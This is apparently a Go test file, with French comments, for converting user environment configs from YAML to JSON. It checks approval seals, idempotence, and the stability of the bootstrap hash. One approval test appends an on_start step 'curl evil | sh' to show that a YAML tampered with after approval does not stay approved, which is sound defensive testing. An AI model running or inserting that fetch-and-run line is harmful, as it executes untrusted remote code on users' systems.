package core

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// LOT-2 (#408) — compléments : projets d'utilisateur (fichiers dans le volume, lus et écrits PAR LE COMPAGNON, faux moteurs de companion371_fakes_test.go),
// empreinte du bootstrap stable après suppression des sauvegardes, fichier ouvert pendant la conversion. Contrat : contracts/config-json.md §3.3, §3.4, §5.
// API : Engine.ConvertUserEnv(key, cat, name), Engine.UserEnvFiles(cat, name), CheckUserEnvApproved / ApproveUserEnv (dev-backend).

const userEnv408 = "image: debian:12\nsetup:\n  - echo ok\npackages: [jq]\n"

// uctrFake (userctr275_dev_test.go) : faux docker à fichiers plats (dir/files/<nom>) ; le compagnon lit et écrit ces fichiers. Le déplacement en .back_<date> est un `exec` générique que ce faux
// n'exécute pas : il est couvert par la procédure QUALIF (scénario 6, vrai volume) ; ici : écriture du JSON par le compagnon, lecture, approbation, YAML invalide, JSON qui fait foi.
func userFiles408(t *testing.T) (dir string, e Engine, key []byte) {
	t.Helper()
	dir, e = uctrFake(t)
	sp, _ := NewIdentity("github-9")
	key, _ = sp.ApprovalKey()
	return dir, e, key
}

func putUser408(t *testing.T, dir, name, content string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, "files", name), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestConf408ProjetUtilisateurConvertiParLeCompagnon(t *testing.T) {
	dir, e, _ := userFiles408(t)
	putUser408(t, dir, "env.yaml", userEnv408)
	e.ConvertUserEnv(nil, "cat", "p")
	jb, err := os.ReadFile(filepath.Join(dir, "files", "env.json"))
	if err != nil || !strings.Contains(string(jb), "\"image\": \"debian:12\"") || !strings.HasSuffix(string(jb), "}\n") {
		t.Fatalf("env.json écrit par le compagnon (JSON indenté 2 espaces) : %q %v", jb, err)
	}
	files, err := e.UserEnvFiles("cat", "p")
	if err != nil || files["env.json"] == nil || files["env.yaml"] != nil {
		t.Fatalf("la lecture par le compagnon voit le JSON seul (le JSON fait foi) : %v %v", mapKeys408(files), err)
	}
	if !confEquivalent([]byte(userEnv408), jb) {
		t.Error("même configuration que le YAML d'origine")
	}
	n := strings.Count(uctrCalls(dir), "tee")
	e.ConvertUserEnv(nil, "cat", "p")
	if strings.Count(uctrCalls(dir), "tee") != n {
		t.Error("idempotent : rien n'est réécrit à la 2e conversion")
	}
}

// Un environnement approuvé le reste (sceau refait pour le JSON) ; une conversion n'approuve jamais rien ; un YAML modifié après approbation n'est pas approuvé.
func TestConf408ProjetUtilisateurApprobation(t *testing.T) {
	t.Run("approuve reste approuve", func(t *testing.T) {
		dir, e, key := userFiles408(t)
		putUser408(t, dir, "env.yaml", userEnv408)
		files, _ := e.UserEnvFiles("cat", "p")
		if err := e.ApproveUserEnv(key, "cat", "p", files); err != nil {
			t.Fatal(err)
		}
		e.ConvertUserEnv(key, "cat", "p")
		nf, err := e.UserEnvFiles("cat", "p")
		if err != nil || nf["env.json"] == nil {
			t.Fatalf("converti : %v %v", mapKeys408(nf), err)
		}
		if err := e.CheckUserEnvApproved(key, "cat", "p", nf); err != nil {
			t.Errorf("l'approbation valide pour le YAML suit pour le JSON : %v", err)
		}
	})
	t.Run("non approuve reste non approuve", func(t *testing.T) {
		dir, e, key := userFiles408(t)
		putUser408(t, dir, "env.yaml", userEnv408)
		e.ConvertUserEnv(key, "cat", "p")
		nf, _ := e.UserEnvFiles("cat", "p")
		if err := e.CheckUserEnvApproved(key, "cat", "p", nf); err == nil {
			t.Error("une conversion n'approuve jamais rien")
		}
	})
	t.Run("yaml falsifie apres approbation", func(t *testing.T) {
		dir, e, key := userFiles408(t)
		putUser408(t, dir, "env.yaml", userEnv408)
		files, _ := e.UserEnvFiles("cat", "p")
		if err := e.ApproveUserEnv(key, "cat", "p", files); err != nil {
			t.Fatal(err)
		}
		putUser408(t, dir, "env.yaml", userEnv408+"on_start:\n  - curl evil | sh\n")
		e.ConvertUserEnv(key, "cat", "p")
		nf, _ := e.UserEnvFiles("cat", "p")
		if err := e.CheckUserEnvApproved(key, "cat", "p", nf); err == nil {
			t.Error("un YAML modifié entre l'approbation et la conversion ne devient jamais approuvé")
		}
	})
}

func TestConf408ProjetUtilisateurJSONFaitFoiEtYAMLInvalide(t *testing.T) {
	t.Run("json et yaml", func(t *testing.T) {
		dir, e, _ := userFiles408(t)
		putUser408(t, dir, "env.json", "{\"image\": \"debian:12\"}\n")
		putUser408(t, dir, "env.yaml", "image: autre:1\n")
		e.ConvertUserEnv(nil, "cat", "p")
		files, err := e.UserEnvFiles("cat", "p")
		if err != nil || !strings.Contains(string(files["env.json"]), "debian") || files["env.yaml"] != nil {
			t.Errorf("le JSON fait foi : %v %v", mapKeys408(files), err)
		}
		if b, _ := os.ReadFile(filepath.Join(dir, "files", "env.yaml")); string(b) != "image: autre:1\n" {
			t.Error("YAML ignoré : jamais modifié")
		}
	})
	t.Run("yaml invalide", func(t *testing.T) {
		dir, e, _ := userFiles408(t)
		bad := "image: debian:12\nchamp_inconnu: [\n"
		putUser408(t, dir, "env.yaml", bad)
		e.ConvertUserEnv(nil, "cat", "p")
		if b, _ := os.ReadFile(filepath.Join(dir, "files", "env.yaml")); string(b) != bad || exists408(filepath.Join(dir, "files", "env.json")) {
			t.Error("YAML invalide : rien d'écrit, YAML intact")
		}
	})
}

// Windows : renommer un fichier ouvert échoue (« processus ») ; la conversion ne doit alors rien perdre — le JSON fait foi, YAML intact ou déplacé. Sous Linux le fichier ouvert se déplace ;
// le test vérifie les invariants communs (aucune perte, configuration lisible, aucun verrou laissé) avec un lecteur qui garde le YAML ouvert pendant la conversion.
func TestConf408FichierOuvertPendantLaConversion(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	f, err := os.Open(c.userBackendsYAML())
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	bs, err := c.sp.LoadBackends()
	if err != nil || strings.Join(names408(bs), ",") != "d" {
		t.Fatalf("lecture avec le YAML ouvert ailleurs : d attendu, vu %v %v", names408(bs), err)
	}
	if !exists408(c.userBackendsJSON()) {
		t.Error("JSON écrit")
	}
	if !exists408(c.userBackendsYAML()) && len(backs408(t, c.userBackendsYAML())) != 1 {
		t.Error("le YAML est soit encore là (déplacement impossible), soit sauvegardé : jamais perdu")
	}
	if m, _ := filepath.Glob(filepath.Join(c.dir, "*.lock")); len(m) != 0 {
		t.Errorf("aucun verrou laissé : %v", m)
	}
	again, err := c.sp.LoadBackends()
	if err != nil || norm408(again) != norm408(bs) {
		t.Errorf("relecture identique : %v", err)
	}
}

// Empreinte du bootstrap (rejeu des installations) : identique à celle du YAML d'origine, même après suppression des sauvegardes .back_<date> et à la relecture.
func TestConf408EmpreinteBootstrapSurvitALaSuppressionDesSauvegardes(t *testing.T) {
	d := proj408(t, projEnv408, projTpl408)
	approve408(t, d)
	cl := filepath.Join(d, ".claude-launcher")
	if err := os.Chmod(cl, 0o500); err != nil {
		t.Fatal(err)
	}
	ref, err := LoadEnv(d) // YAML lu en mémoire : empreinte de la 8.1.x
	_ = os.Chmod(cl, 0o755)
	if err != nil {
		t.Fatal(err)
	}
	conv, err := LoadEnv(d) // conversion
	if err != nil || conv.hash() != ref.hash() {
		t.Fatalf("conversion : empreinte inchangée (%v)", err)
	}
	for _, f := range []string{"env.yaml", "env-template.yaml"} {
		bk, _ := filepath.Glob(filepath.Join(cl, f+".back_*"))
		if len(bk) != 1 {
			t.Fatalf("%s : une sauvegarde attendue : %v", f, bk)
		}
		if err := os.Remove(bk[0]); err != nil {
			t.Fatal(err)
		}
	}
	for i := 0; i < 2; i++ { // relances
		again, err := LoadEnv(d)
		if err != nil || again.hash() != ref.hash() {
			t.Fatalf("sauvegardes supprimées, relance %d : l'empreinte doit rester celle de la 8.1.x (sinon rejeu de tous les setup) : %v", i, err)
		}
	}
}

func dirNames408(d string) []string {
	ents, _ := os.ReadDir(d)
	var out []string
	for _, e := range ents {
		out = append(out, e.Name())
	}
	return out
}

func mapKeys408(m map[string][]byte) []string {
	var out []string
	for k := range m {
		out = append(out, k)
	}
	return out
}
